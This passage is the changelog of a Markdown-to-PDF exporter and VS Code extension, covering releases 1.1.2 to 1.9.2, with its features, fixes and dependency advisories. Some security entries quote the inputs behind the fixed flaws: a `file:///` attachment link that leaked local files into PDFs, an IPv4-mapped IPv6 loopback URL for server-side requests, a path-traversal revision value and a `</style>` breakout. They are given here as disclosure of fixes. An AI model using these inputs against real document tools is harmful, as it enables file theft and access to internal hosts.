# Changelog

All notable changes to **platen-markdown-export** and its VS Code extension, which
are versioned and released together.

Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/);
versioning follows [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [1.9.2] - 2027-01-02

### Security

- **The advisories that failed CI's `npm audit --audit-level=high` are closed.**
  es-toolkit 1.52.0 → 1.54.0 under Mermaid (GHSA-mc5p-3gj7-h877), css-what
  8.0.0 → 8.1.0, and domutils 4.1.2 for both copies under `@antv/infographic`
  (six denial-of-service advisories on deeply nested documents, among them
  GHSA-42h4-gpjh-8xhf); linkedom moves 0.18.13 → 0.18.15 with them. The HTML
  parser under linkedom still asks for domutils 3, which has no fixed release,
  so an `overrides` entry in `package.json` gives it 4.1.2: drop that entry once
  the parser asks for domutils 4 itself. Infographic output is unchanged, byte
  for byte, on the default sample.
- js-yaml 3.15.2 → 3.15.3 under `front-matter` (GHSA-2xrw-5p2q-h55j), published
  after the updates above.

### Fixed

- **Windows: `--setup` started from PowerShell 7 installs WeasyPrint again.** The
  download was verified and then failed to unpack with 'Cannot find an overload
  for "ExtractToDirectory"', because Windows PowerShell inherited PowerShell 7's
  module path. Setup then fell back to pip, which lacks the GTK runtime, so every
  PDF export failed.

## [1.9.1] - 2026-12-23

The first published release of what 1.9.0 lists: 1.9.0 was tagged, but its
release run failed in a test and nothing was published.

### Fixed

- **VS Code on Linux: a failed lint or cover run says why.** The editor's Node
  prints a warning of its own before the CLI's message, and the extension gave
  that warning as the reason in its output channel.

## [1.9.0] - 2026-12-23

### Added

- **Several documents in one run.** Name more than one file, or a folder, and
  each document exports with the same flags: one result line per document, a
  summary, and the worst exit code of the runs. A folder is searched with its
  subfolders for `.md` files whose own frontmatter declares a `Mode`; hidden
  folders and `node_modules` are skipped. A document that fails does not stop
  the others. Each document runs in a process of its own, at most
  `EXPORT_PDF_CONCURRENCY` at a time, and they share that number as one render
  budget. Two documents that write the same output file fail the run.
  `--output`, `--watch`, `--open`, `--diff`, `--inspect`, `--preview-cover`,
  `--json` and `--tag` take a single document and exit 2 with more.
- **`--tag`: a release recorded in git.** With `--release`, the document is
  committed as it was released, that file alone, and the commit gets an
  annotated tag `<name>-Rev<revision>`, which `--diff` can then name. Spaces in
  the document's name become hyphens in the tag. Other staged changes stay staged, and nothing is pushed. A folder that is no git
  work tree, a tag that exists, a merge or rebase in progress, a missing git
  identity or a name git does not allow in a tag is refused with exit 2 before
  anything is exported. Commit hooks and signing apply as usual; a commit a
  hook added other files to is taken back. With `--strict`, a run that raised a
  warning is not committed, not tagged and not released.
- **Review marks.** The five CriticMarkup forms render: `{>> comment <<}` as a
  labelled note in the line, `{== text ==}` highlighted, `{++ text ++}` and
  `{-- text --}` with the insert and delete tints, `{~~ old ~> new ~~}` as
  both. They work in table cells, headings and included documents, and a mark
  on lines of its own holds whole blocks. Comment text never starts markup,
  removed text reads no file, and marks in code stay as typed. A released
  document that still has any warns, so `--strict` refuses it; `--inspect`
  reports `reviewMarks`. The comment label follows `Lang`.
- **Review date.** `Review Date: 2027-03-01` in the frontmatter records when a
  document has to be looked at again. Once that day has passed the export warns,
  so `--strict` refuses it, and `--lint` reports `review-overdue` (which
  `--lint-skip` accepts). `--inspect` reports `reviewDate` and `reviewOverdue`.
  A value that is not a date warns.
- **Uncontrolled-copy line.** `Uncontrolled Copy: true` prints a line up the
  right margin of every PDF page, after the cover, with a phrase and the export
  date, in the document's `Lang`. A string replaces the phrase. Header, footer
  and page margins are unchanged.
- **Keywords and subject.** `Keywords` (a list or a comma-separated string) and
  `Subject` in the frontmatter are written to the PDF's document information and
  to `<meta>` tags in the HTML export.
- **Attach the source.** `Attach Source: true` embeds the document's Markdown
  file in the PDF, byte for byte as it was rendered and under its own name.
  WeasyPrint reads it from the exporter's local server, so it still runs with
  `http`, `https` and `data` as the only schemes it may read. A `PDF Variant`
  that does not allow the attachment (PDF/A-1, PDF/A-2, PDF/A-4u, PDF/X), a
  WeasyPrint without `--attachment`, or an attachment it could not load is a
  warning, and the PDF is written without it.
- **Fillable PDF.** `PDF Forms: true` makes task-list checkboxes and the empty
  name, date and signature cells of the sign-off table fields that can be
  filled in; `[x]` starts ticked. Field names are generated, and a form control
  the document wrote as HTML is shown as static text, never as a live field.
  In PDF/A and PDF/X, or with a WeasyPrint without `--pdf-forms`, it is a
  warning and the PDF is static. The HTML export does not change.
- **Numbered references.** `[](#fig-pump){.ref}` renders the label and number
  of the caption it points at ("Figure 3", in the document's `Lang`), or the
  number of a numbered heading, as a link. Text between the brackets is kept in
  front, and `{.ref .page-ref}` adds the page number. A caption takes an id of
  its own on its line: `Figure: Pump layout {#fig-pump}`. A reference to an
  anchor that does not exist, or that has no number, is a warning. The label is
  read from the target, so it cannot differ from it.
- **Appendices.** A heading marked `{.appendix}` is labelled "Appendix A.",
  "Appendix B." in the document's `Lang`, and with `Numbered Headings` on its
  sub-headings are numbered `A.1`, `A.1.1`. The labels are given in the same
  pass as the heading numbers, before the table of contents is rebuilt, so the
  two always agree. A numbered reference to an appendix shows "Appendix A".
- **Excel includes.** `[!include](bom.xlsx)` renders a sheet of an Excel
  workbook as a table at every export: the first visible sheet, a named one with
  `#Sheet`, or a cell range with `#Sheet!A1:D20`. The first row is the header,
  formula cells show the result the workbook stored, numbers and dates follow
  the cell's format, and number columns are right-aligned. Every cell is read as
  text, so a workbook can never start markup. A workbook that is too large,
  damaged, encrypted, or has no such sheet or range is a warning and nothing is
  included. New dependencies, none with dependencies of its own: `fflate`
  (MIT), `sax` (BlueOak-1.0.0) and `numfmt` (MIT).
- **Include by region.** `[!include](client.ts#region=setup)` takes the lines
  between `#region setup` and its `#endregion`, in any comment style editors
  fold on (`//`, `#`, `--`, `/* */`, `<!-- -->`, `#pragma region`, Visual
  Basic's `#Region "setup"`). Marker lines are left out, those of nested regions
  too, and shared indentation is dropped. It works wherever a `#L` range does,
  with a language title as well. A region that does not exist is a warning that
  names the regions the file has, and nothing of the file is included.
- **Code titles.** `title="src/index.ts"` in a fence's info string draws a
  header on the code block, in the PDF and the HTML export. It works beside
  line highlighting, line numbers and the `copy` / `nocopy` flags, and is not
  part of what the Copy button copies. The title is text, never markup. On a
  diagram fence it is a warning and changes nothing.
- **QR codes.** A ` ```qr ` fence renders its content as a vector QR code in PDF
  and HTML, takes a `Figure:` caption, and has one option, `size=` (default
  30 mm). Nothing is fetched. Content too long for a QR code warns and renders
  nothing. The encoder is `qrcode-generator` 2.0.4 (MIT, no dependencies).
- **Work-instruction steps.** `::: steps` around an ordered list lays each item
  out as a step: a number badge, the text, and the step's first image beside it,
  with its `Figure:` caption. A step is not split across pages, and the colours
  are the theme's own. A container without an ordered list warns.
- **Image callouts.** `{callouts="1:20%,35%; 2:60%,70%"}` on an image draws
  numbered markers at those percentages of the image, in PDF and HTML, inside
  steps or anywhere else. A malformed value warns and draws the plain image.
- **One document, several audiences.** `::: only internal` and
  `::: except customer` mark content for the readers who should or should not
  get it, and `--audience <name>` (or `Audience` in the frontmatter) chooses who
  an export is for; `all` exports everything. A block that is left out is taken
  out of the text before anything reads it: no hidden HTML, no heading in the
  table of contents, no number used up, no included file opened. With no
  audience chosen, `only` blocks are left out and the run warns, so `--strict`
  exits 6. An audience other than the document's own is added to the output
  name (`<name>_Rev<r>_<audience>.<ext>`). Included files and both sides of a
  `--diff` redline are filtered too, and `--inspect` reports `audience`.
- **Output patterns.** `--output-pattern "{title} - {date}"` (or
  `Output Pattern` in the frontmatter) names the output after the document
  instead of `<name>_Rev<revision>`. Tokens: `{name}`, `{title}`, `{revision}`,
  `{status}`, `{date}`, `{audience}`, `{profile}` and `{lang}`; an unknown one
  exits 2, and one without a value is left out. The output stays next to the
  input: path separators, `..`, control and reserved characters in a value are
  replaced, so no `Title` can write elsewhere. The redline suffix is kept.
- **Profiles.** `"profiles"` in a `platen-markdown-export.json` holds named sets
  of settings (`theme`, `style`, `mode`, `audience`, `outputPattern` and
  `frontmatter`), and `--profile <name>` exports with one. A profile wins over
  the document's frontmatter and an explicit flag wins over the profile. An
  unknown profile exits 2 and lists the known ones. Nothing of a profile is
  written into the document, on a release either, and it cannot set the
  document's status, date or revisions.
- **`--lint --json`.** The findings as one JSON document, `{ file, findings }`,
  each finding with its rule, its message and the line in the linted file.
  A finding inside an included file has the line of the `[!include]` that
  brought it in, and names it in `include`.
- **Lint in the Problems panel.** The VS Code extension shows the findings of
  `--lint` as warnings on their lines, for every Markdown file that declares a
  `Mode`, on open and on save. `platenMarkdownExport.lint.enabled` switches it
  off; `platenMarkdownExport.lint.skip` leaves rules out.
- **MCP server 0.3.0: lint, redline and theme scaffolding.** `lint_document`,
  `redline_document` and `scaffold_theme` drive `--lint --json`, `--diff` and
  `--init-theme`, and return structured results. An argument that starts with
  `-` is refused.
  `export_document` and `validate_document` accept `audience`, `profile` and
  `outputPattern`.

### Changed

- **`--input` is repeatable.** The last one used to win and the others were
  dropped without a word; now they are all exported.
- **A first positional argument that is a document is no longer read as the
  stylesheet.** `a.md b.md` used to inline `a.md` as CSS into `b.md`. A
  stylesheet in front (`theme.css doc.md`) works as before.
- **An include of an `.xlsx`, `.xlsm`, `.xls` or `.xlsb` file no longer quotes the
  binary file as a code block.** The first two render a table; the last two are a
  warning that asks for an `.xlsx`.
- `--lint` opens the document read-only, so the text it judges is the text on
  disk.

### Fixed

- **A caption or heading with a `$` in it is listed as written.** A caption such
  as `Table: Costs $1000` put a copy of the table of contents in the middle of
  its List of Tables entry, and `$&` in a heading did the same to the table of
  contents: the text was read as a replacement pattern.
- **A redline keeps the attributes of a link with the link.** In a changed
  paragraph, `[text](#anchor){.page-ref}` could be cut in two by a revision
  mark, which showed `{.page-ref}` as text and lost the page number.
- **A `Revision` cannot move the output out of the document's folder.** The
  default output name took the revision as written, so `Revision: "/../x"` wrote
  the export somewhere else. It is now made safe for a file name, as the tokens
  of an output pattern are.
- **A frontmatter value cannot close the `<style>` block it is written into.**
  A watermark text, a running header or a classification that held `</style>`
  ended the stylesheet there, and what followed was read as HTML. Such a value
  now stays text.

## [1.8.1] - 2026-12-22

### Fixed

- **A directive inside a nested code fence is shown, not run.** A fenced code
  block inside a list item, an admonition, a definition or a footnote sits
  further in than a top-level one, and `[!include]` and `[!approvals]` did not
  see it as a fence there: the included file, or the sign-off table, landed in
  the middle of the example. The same went for a fence that opens on the list
  marker line (`` - ```md ``), and image paths in such a fence of an included
  file were rewritten to absolute ones. The Markdown parser now says where a
  fence is, so a fence counts wherever its container puts it. Indented code
  with no fence is treated as before.
- **A fence on a list marker line no longer switches off the directives after
  it.** Its closing line was read as the start of a new code block, so every
  `[!include]` below it was left as written.
- **Lines inside an indented admonition (`!!! note`) are numbered from the top
  of the document.** The parser counted them from the admonition's own first
  line, which is what hid a fence there.

## [1.8.0] - 2026-12-22

### Added

- **Redline between revisions.** `--diff <ref|file>` exports the document with
  what changed since an earlier version drawn on it: inserted text green and
  underlined, deleted text red and struck through, a change bar beside every
  block that was added, removed or changed, and a legend with the counts. The
  earlier version is a file or a git ref. Tables are compared row by row and
  lists item by item. Deleted content is shown as the text it was and does
  nothing: a deleted image is not read, a deleted diagram is not rendered, a
  deleted heading is not in the table of contents. The redline is written as
  `<name>_Rev<r>_redline.<ext>` and the source document is never written.
- **Data includes.** `[!include](parts.csv)` renders a `.csv` or `.tsv` file as
  a table at every export: first record as the header, commas or semicolons
  (the first line decides), quoted fields as CSV defines them, numeric columns
  right-aligned. Every cell is read as text, so data can never start markup. A
  `#L` range takes those lines and keeps the header; a language title
  (`"csv"`) still quotes the file as source.
- **Approval block.** `Approvals` in the frontmatter (rows of `Role`, `Name`,
  `Date`) renders a sign-off table with an empty signature column, in front of
  the table of contents or where `[!approvals]` stands. A released document
  with an open row warns, so `--strict` refuses it. `--inspect` reports
  `approvals` and `approvalsOpen`. Labels follow `Lang`.
- **Document register.** `Document Register: true` lists every document
  included whole (title, revision, status, date, read from that document's own
  frontmatter) in a table after the table of contents.
- **`--lint`.** Checks a document's structure without rendering a diagram or
  writing anything: skipped heading levels, images without alt text, a table
  without a caption in a document that captions others, links to anchors that
  do not exist, links with no target or text. Each finding is a warning naming
  its rule, so `--strict` exits 6. `--lint-skip <rules>` leaves rules out.
- **`--init-theme <dir>`.** Scaffolds a new theme: a working copy of the
  default theme under the folder's name, with a sample document that exports
  as it stands and a README. An existing non-empty folder is refused.
- **Container image and GitHub Action.** A `Dockerfile` that builds an image
  with WeasyPrint, Chromium and fonts, running as an unprivileged user, and an
  `action.yml` that exports documents on a Linux runner (inputs: `files`,
  `mode`, `theme`, `theme-path`, `strict`, `lint`, `lint-skip`,
  `weasyprint-version`, `mermaid`, `args`). No
  image is published to a registry.
- **`hasAttr` in `attributes.ts`**, for "does this tag carry the attribute at
  all": it sees the valueless spelling `attrOf` cannot, and ignores a name that
  only appears inside a quoted value.
- **`Variables File`.** A frontmatter key naming a JSON or YAML file of
  `{{Name}}` values, relative to the document. The document's own `Variables`
  win name by name, a missing or malformed file is a warning, and `--watch`
  follows the file.

### Changed

- **An include of a `.csv` or `.tsv` file now renders a table.** Before 1.8.0
  `[!include](parts.csv)` quoted the file as a code block. A document that
  relied on that keeps it by naming the language:
  `[!include](parts.csv "csv")`.

## [1.7.0] - 2026-12-18

### Added

- **The cover in the VS Code preview.** A document whose `Mode` includes `pdf`
  shows its cover at the top of the built-in Markdown preview, as the PDF will
  show it, built from the editor's unsaved text by the same code the export
  uses. It rebuilds as you edit the frontmatter or any file the cover reads,
  scales to the pane's width (never past its paper size), keeps the previous
  cover on screen while a newer one builds, and shows a one-line box with the
  reason when it cannot be built. The preview's body now uses the theme and
  style the cover resolved, project defaults included. Decision record:
  `docs/adr/0001-cover-in-the-live-preview.md`.
- Extension settings `platenMarkdownExport.preview.cover` (default on) and
  `platenMarkdownExport.preview.coverRemoteImages` (default on).
- CLI `--preview-cover`: prints a document's cover for a live preview as JSON,
  reading the text on stdin and writing nothing. `--no-remote-images` gives
  each remote image a placeholder instead.
- Remote cover images for the preview are fetched over HTTPS only, within 5 s
  and 10 MB, kept only if they decode as an image (rasters re-encoded, SVG
  passed through), and never written to disk.
- Themes may carry `css/cover.preview.css`, applied to the preview's cover only,
  for where Chromium and WeasyPrint lay out the same cover CSS differently.
  `modern`, `solarized` and `uncover` ship one.

### Changed

- The preview kit's `preview-plugin.js` exports `PREVIEW_BODY_OPEN` and
  `PREVIEW_BODY_CLOSE`, and `selectPreview` accepts the exporter's `resolved`
  theme and style.

## [1.6.2] - 2026-12-07

### Changed

- Dependencies updated: mermaid 12.4.1, @hpcc-js/wasm-graphviz 1.32.0,
  sharp 0.35.6, the optional playwright 1.65.2, and the lint and type
  tooling (eslint 10.16.0, typescript-eslint 8.74.0, @types/node 26.6.11).

### Security

- mermaid 12.4.1 brings dompurify 3.5.1, closing two high-severity
  `SAFE_FOR_TEMPLATES` bypasses (GHSA-qm7q-q8h9-jg8q, GHSA-hrxw-jjj6-2g2j).
- The VS Code extension ships MCP server 0.2.1, whose cross-spawn 7.1.2 closes
  three critical Windows command-injection advisories (GHSA-ghv9-86vm-4v8m,
  GHSA-m6qr-m48x-3xhh, GHSA-w3gc-668g-rf8f).

## [1.6.1] - 2026-12-01

### Changed

- **macOS `--setup` no longer falls back to pip without Homebrew.** A Mac with
  Homebrew in a custom prefix, MacPorts or conda that relied on that pip path
  now gets the install-Homebrew message; install WeasyPrint yourself there
  (an existing WeasyPrint is found and left alone).

### Fixed

- **The VS Code extension no longer needs Node.js installed.** It runs the CLI
  on VS Code's own runtime (`ELECTRON_RUN_AS_NODE`), so a fresh Mac with no
  Node and no Homebrew no longer stops at `spawn node ENOENT` with nothing it
  can install. The same runtime starts the MCP server. A `nodePath` you set
  still wins (its default is now empty), and VS Code older than 1.90 falls back
  to `node` on PATH, as does an editor whose binary does not run as Node.js
  (checked once per session). draw.io and the app that opens a finished export
  (`--open`) are started without the variable, so an Electron app among them
  is not turned into Node.js.
- **macOS setup without Homebrew says what to do.** `--setup` used to warn,
  try pip, and end at "Python 3 not found. Install it with: brew install
  python" on a Mac that has no brew; even with Python, pip cannot install the
  Pango and Cairo libraries WeasyPrint needs. It now stops at once and says to
  install Homebrew from https://brew.sh. The extension checks for Homebrew
  before running setup and offers **Install Homebrew in Terminal**, which opens
  a terminal with Homebrew's official installer typed in for you to run.

## [1.6.0] - 2026-11-30

### Added

- **MCP server** (`mcp-server/`). Exports, validates and inspects documents,
  lists themes, styles and templates, and scaffolds new documents from an AI
  client, by driving this CLI. Versioned on its own; see
  `mcp-server/CHANGELOG.md`.
- **The VS Code extension offers the MCP server to VS Code** (1.101 and
  later). Copilot agent mode and other MCP clients in VS Code get the Platen
  tools with nothing to configure. The server ships inside the .vsix as one
  ~1.3 MB file and runs on the extension's own CLI, Node, `env` and theme
  folders. New setting `platenMarkdownExport.mcp.enabled` (default on,
  user only).

### Fixed

- **Output cut at 8 KB under Node 20 on macOS.** A run whose whole result is
  text (`--frontmatter-schema`, `--init`, `--list-* --json`, a usage error)
  exited straight after writing it, and a reader that drained the pipe slowly
  got the first 8 KB and exit 0: a cut JSON document or half a template, as a
  success. The CLI now exits once stdout and stderr have flushed.

## [1.5.8] - 2026-11-30

### Fixed

- **draw.io is found on Windows on ARM.** The arm64 draw.io installer puts the
  app in `Program Files (x86)`, a folder the lookup never checked, so `--setup`
  installed draw.io and then reported it missing. The lookup now checks
  `Program Files (x86)` too, takes the Program Files folders from the
  environment rather than assuming `C:`, and falls back to the path draw.io's
  uninstall entry records in the registry.
- **`--setup` no longer reports an installed draw.io as a failed install.**
  winget exits non-zero with "No available upgrade found" when draw.io is
  already there, which `--setup` read as "Automatic draw.io install failed".
  It now looks for draw.io again before saying so.

## [1.5.7] - 2026-11-30

### Fixed

- **The VS Code extension now works on Windows on ARM.** Releases built no
  `win32-arm64` .vsix, so VS Code installed the `win32-x64` one, whose bundled
  sharp carries only the x64 binary. With a native arm64 Node every export and
  `--setup` failed with "Could not load the sharp module using the win32-arm64
  runtime". The release now builds a `win32-arm64` package with its own sharp
  binary.

## [1.5.6] - 2026-11-26

### Fixed

- **Mermaid labels no longer spill out of their nodes in the PDF.** Mermaid
  wrapped long labels inside an HTML `<foreignObject>`, and the SVG text that
  replaced it for WeasyPrint kept only the explicit `<br>` breaks, so a wrapped
  line came out as one long line across the node border. Labels also looked
  bold in a `classDef`-styled node. Diagrams now render with native SVG labels
  (`htmlLabels: false`), wrapped by the browser at 200 px.
- **Edge labels sit on a solid background.** The line no longer runs through
  the text of a label such as `-->|job queue|`.

## [1.5.5] - 2026-11-22

### Fixed

- **`--release` no longer writes a default Author into the document.** The new
  `Revisions` row took its author from the frontmatter with `frontmatterDefaults`
  applied, so an `Author` from a config file could end up in the document's own
  history. It now comes from the entry before it or the document's own `Author`.
- **A document whose keys are written in capitals is released correctly.** The
  export read `STATUS: Released` and `REVISIONS:` in any casing, but the release
  only rewrote `Status`/`status`: the revision was bumped while no row was
  appended and the status stayed Released, so every later `--release` cut
  another one. The date stamp likewise skipped such documents. Every key is now
  matched in any casing and keeps its own spelling, including in the new row.
- **`--release` no longer rewrites the revision history.** In a `Revisions` row
  whose `Revision` was not its first key (`- Date: ...` then `Revision: 1`),
  the release changed that row's number too, so every row in the history ended
  up with the new revision. It now moves `Revision` and resets `Status` only at
  the top level and under `Document Info`; history rows and `Variables` entries
  are left alone.

### Changed

- Every edit the export makes to the source document (date stamp, TOC link
  cleanup, release) now goes through one module, `source-writeback.ts`, with one
  change check before every write. No behaviour change beyond the fixes above;
  `--release` on an HTML input now says there is no Markdown document to release
  instead of reporting the Status as not set.

## [1.5.4] - 2026-11-17

### Changed

- **Dependencies updated.** `katex` 0.19.1, `playwright` 1.65.1,
  `@hpcc-js/wasm-graphviz` 1.30.0, `markdown-it-anchor` 10.1.0, and the
  development tooling (`eslint` 10.15.0, `typescript-eslint` 8.72.2,
  `@types/node`, `@types/vscode`, `@vscode/vsce` 4.1.1, which needs Node 22 to
  package the extension). Playwright 1.65 uses a newer Chromium for Mermaid
  diagrams: run `platen-markdown-export --setup` once to fetch it.
- **Mermaid 12.** `mermaid` 11.17.2 to 12.3.0. Flowcharts are drawn
  differently: edges run in right-angled segments with rounded corners instead
  of smooth curves, and nodes are wider. Other diagram types look as before.
  Mermaid 12's new default look (`neo`) is not used: it strokes nodes with an
  SVG gradient that WeasyPrint prints as solid blue, so the exporter pins the
  `classic` look.
- `typescript` stays on 6: `typescript-eslint` does not accept TypeScript 7
  yet.

### Fixed

- **Formulas are rendered by the same KaTeX that styles them.** The math
  plugin carried its own older KaTeX (0.16) while the stylesheet and fonts came
  from the project's copy. KaTeX 0.19 renamed the classes its markup uses, so
  the two have to match; an `overrides` entry now makes the plugin use the
  project's KaTeX. Together with Mermaid 12 this clears every advisory
  against a production dependency.

## [1.5.3] - 2026-11-17

### Security

- **A document can no longer make WeasyPrint read a local file.** The proxy
  added in 1.5.2 guards the network, but WeasyPrint reads a `file://` URL
  straight off the disk, and embeds what it reads. A document containing
  `<link rel="attachment" href="file:///…">` put any file the exporting user
  could read into the PDF as an attachment that no page shows, so exporting a
  document someone sent you and returning the PDF could hand them that file.
  WeasyPrint is now started with `--allowed-protocols http,https,data`. A
  refused URL is logged as a warning, so `--strict` refuses the export. A
  document's own assets are unaffected: they are relative references served
  over `http`. On a WeasyPrint without that option the export still runs, and
  warns when the document mentions a `file:` URL.

### Fixed

- **An encoded NUL byte in an asset URL no longer crashes the export.**
  `<img src="a%00.png">` ended the run with a stack trace: the local server
  passed the decoded path to `fs.readFile`, which throws on a NUL. Such a
  request now gets a 400, and anything else a request handler throws becomes a
  500 for that request alone.
- **WeasyPrint no longer outlives a stopped export.** When the exporter was
  stopped mid-run (Ctrl-C, `--watch` ending, an editor cancelling), WeasyPrint
  kept running and left its `.name.pdf.<pid>.tmp` file in the document's
  folder. It is now stopped with the exporter and the temp file removed.

## [1.5.2] - 2026-11-10

### Security

- **WeasyPrint can no longer fetch what the exporter refused.** A URL the
  pipeline did not inline, such as an image whose fetch was refused, a `url()`
  in a `<style>` block or a `style` attribute, or an `@import`, was requested
  by WeasyPrint itself with none of the private-address rules. A document could
  therefore still pull a page off loopback, an intranet host or the cloud
  metadata endpoint into its PDF, right after the log said the fetch was
  refused. The local document server now doubles as WeasyPrint's HTTP proxy
  (`http_proxy` / `https_proxy` are set for the WeasyPrint process only), so
  every request it makes goes through the same guard: plain `http` is fetched
  by the exporter's own fetcher, `https` is tunnelled only to an address the
  guard accepts. A blocked request is logged as a warning, so `--strict`
  refuses it. `EXPORT_PDF_ALLOW_PRIVATE_HOSTS=1` still opts a machine in.
  Proxy variables already in the environment are not passed on to WeasyPrint.
- **The private-address guard recognises an IPv4 address inside an IPv6 one.**
  `http://[::ffff:127.0.0.1]/` was fetched: the URL parser rewrites the dotted
  form to hex groups (`::ffff:7f00:1`) before the check ran, and the check only
  knew the dotted spelling. IPv4-mapped, IPv4-compatible, NAT64 (`64:ff9b::/96`)
  and 6to4 (`2002::/16`) addresses are now judged as the IPv4 address they
  carry.

### Fixed

- **A symlinked document stays a symlink.** Stamping the revision date, bumping
  a release or writing an output through a symlink replaced the link with a
  regular file and left the file it pointed at unchanged. Writes now go to the
  link's target.
- **Image paths in an included file are rewritten in the right places.** A
  code block in an included file that showed image syntax had the sample
  rewritten to the exporting machine's absolute path; fenced code is now left
  alone. A hand-written `<img src="...">` in an included file kept its relative
  path and was reported missing; it is now resolved against the included file's
  own folder, like the markdown form.

## [1.5.1] - 2026-11-10

### Fixed

- **`[!include]` no longer expands inside fenced code blocks.** A document that
  showed the syntax in a code block, such as a README documenting the feature,
  got the referenced file spliced into its example. Directives are now only
  resolved outside backtick and tilde fences (CommonMark rules for opening and
  closing, CRLF files included).
- **An `[!include]` pointing at a directory is skipped with a warning** instead
  of crashing the export with `EISDIR` and exit code 1.

### Added

- **The VS Code extension publishes itself to the Marketplace.** A new
  `publish.yml` workflow runs after every successful tag release and publishes
  that release's per-platform `.vsix` files through Marketplace Trusted
  Publishing (`vsce publish --oidc`), so no Personal Access Token is stored. It
  publishes the files the release already tested rather than rebuilding them,
  and can be run by hand for an existing tag.

## [1.5.0] - 2026-11-03

### Changed

- **Page references follow the document language.** The text after a
  `{.page-ref}` link now comes from `Lang`, so a Dutch document prints
  "(blz. 12)" instead of "(page 12)" (`de` "S.", `fr` "p.", `es` "pág.",
  English otherwise). The exporter writes the wording after the theme
  stylesheet, so an external theme that still hardcodes " (page " is
  overridden too; the built-in themes now only style the number.

## [1.4.0] - 2026-11-03

### Added

- **Themes can bring their own document templates.** A `templates/` folder next
  to a theme's `theme.json` is searched after `templatePaths` and before the
  built-in templates, so registering the theme (`--theme-path`, `themePaths`, or
  the VS Code setting) is all it takes for **New Document** and
  `--list-templates` to offer them.

### Fixed

- The test suite no longer reads the developer's own user config, which added
  template roots and failed the template listing test on any machine that had
  one.

### Security

- **markdown-it 15.0.1 → 15.0.3.** Fixes three quadratic-time denial-of-service
  advisories (GHSA-r7fv-28h4-cvq7, GHSA-vfgh-jcmw-g37q, GHSA-gfr2-rv44-r23c) that
  failed CI's `npm audit --audit-level=high`.

## [1.3.2] - 2026-11-03

### Fixed

- **`Style: { Name, Image }` keeps a style's own gradient.** A theme style that
  sets a `gradient` of its own, such as one running between two brand colours,
  lost it as soon as a document added a cover photo: the wash was rebuilt from
  the palette's single main colour. Each colour in the style's gradient now
  keeps its hue over the photo and takes the overlay opacity in order, from the
  first stop to the last.
- Writing a style name under `Style.Color` now says which key to use (`Name:`)
  instead of only reporting an unknown colour name.

## [1.3.1] - 2026-10-17

### Fixed

- **The extension's integration tests no longer hang CI.** 1.3.0 made
  "Document type" the wizard's first question, and a test that answered only the
  title left a real picker open. Nothing ever answered it, so the CI job ran until
  GitHub stopped it after six hours. The tests now answer the new step and cover
  templates in both wizards and frontmatter suggestions. The test runner also
  makes any prompt a test did not answer fail at once, naming the prompt, and
  gives each test a two-minute limit.
- The integration tests use an installed VS Code again instead of downloading
  one. Newer releases name the macOS binary `Code` rather than `Electron`.

### Security

- **sharp 0.35.5**, for an advisory in its bundled librsvg (CVE-2026-96889).
- **source-map-js 1.2.2** (pulled in through `@antv/infographic`) and
  **dompurify 3.4.17** (through `mermaid`), from `npm audit fix`. The remaining
  low and moderate findings need breaking upgrades of `front-matter`, `mermaid`
  and `@traptitech/markdown-it-katex`, and are left for a separate change.

## [1.3.0] - 2026-10-16

### Added

- **Document templates.** `--init --template report` starts a document from a
  template for its kind: the frontmatter it needs plus the outline of its
  sections. Four ship with the tool (`report`, `technical-design`,
  `meeting-notes`, `how-to`), and `--list-templates` shows them. Your own go in
  any folder named by `--template-path`, `EXPORT_TEMPLATE_PATH` or `templatePaths`
  in `platen-markdown-export.json`, and one called `report` replaces the built-in
  one. A template can preset any key and add its own `Document Info` labels. The
  title, author, date and revision always belong to the new document, and
  `{{Title}}`, `{{Author}}` and `{{Date}}` in the body are filled in. See
  `docs/TEMPLATES.md`.
- **Frontmatter defaults.** `frontmatterDefaults` in `platen-markdown-export.json`
  gives every document under that folder the keys it does not set itself, such as
  the theme, style, classification or a `Customer` variable, so a customer folder
  brands everything in it. The nearest config wins, the document always wins, and
  `Variables` merge per name. Nothing is written into the document, and the export
  log says which file each default came from. `Title`, the revision keys, `Mode`
  and `Export On Save` cannot be defaults, and are ignored with a warning.
- **VS Code: the wizards ask for a document type first.** **New Document** and
  **Frontmatter Wizard** offer a blank document, the built-in templates and your
  own, and skip the questions a template already answers. Filling in an existing
  document adds only the template's frontmatter.

### Fixed

- **A document with no table of contents no longer warns about one.** Without a
  "Contents" heading, the first bullet list in the document was taken for the
  TOC. When it had no links, the export warned "Could not detect TOC" and
  `--strict` failed. It now warns only when a Contents heading is followed by
  something that is not a TOC.

## [1.2.0] - 2026-10-16

### Added

- **Misspelled frontmatter keys are reported.** `Revison: 2` or
  `Clasification: Internal` used to be ignored without a word, so the export ran
  and the setting silently did nothing. Now you get a warning that names the key
  it probably meant, and `--strict` fails on it. The same goes for keys inside a
  `Revisions` row, an inline `Style` and a `Cover Logo` entry, and for the right
  key written with `_` or `-` (`cover_title_color`). Keys that look nothing like
  ours, such as another tool's `tags` or `marp`, are still left alone.
- **`--frontmatter-schema` prints a JSON Schema of every frontmatter key**, for
  an editor or a CI validator. The same schema ships in the package as
  `schema/frontmatter.schema.json`.
- **VS Code: suggestions and hover help inside the frontmatter.** Start typing
  a key and the extension offers every key the exporter reads, leaving out the
  ones the document already sets. After `Key: ` it offers the values: the
  options for `Classification`, `Orientation` and `PDF Variant`, `true`/`false`,
  your installed themes for `Theme`, and that theme's styles for `Style`.
  Hovering a key explains it. The list comes from the CLI's
  `--frontmatter-schema`, so it always matches the exporter. Red Hat's YAML
  extension cannot do this: it does not look inside Markdown files
  (redhat-developer/vscode-yaml#207). Turn it off with
  `platenMarkdownExport.frontmatterCompletion: false`.

### Changed

- **One table now lists every frontmatter key** (`src/frontmatter-keys.ts`). The
  typo warnings and the schema are both built from it, and a test fails when the
  exporter reads a key the table does not list.
- **Internal tidy-up with no change in behaviour.** `--setup`, `--check-setup`
  and `--clear-cache` moved out of `main()` into `src/commands.ts`, and input path
  resolution into `plan.ts`, both with tests. The VS Code extension's two wizards
  moved from `extension.ts` into `wizard.ts`, and the logic they use moved into
  `core.ts` with tests.

## [1.1.3] - 2026-10-05

### Changed

- **The status bar and the export progress popup say Platen Markdown Export.**
  Both still read "Markdown Export" after 1.1.2 renamed the right-click
  submenu, so the extension went by two names.

## [1.1.2] - 2026-10-05

### Changed

- **The right-click submenu is now called Platen Markdown Export.** It was
  "Markdown Export", which did not match the extension's name. The commands
  inside it lose their repeated "Markdown Export:" prefix, since the submenu
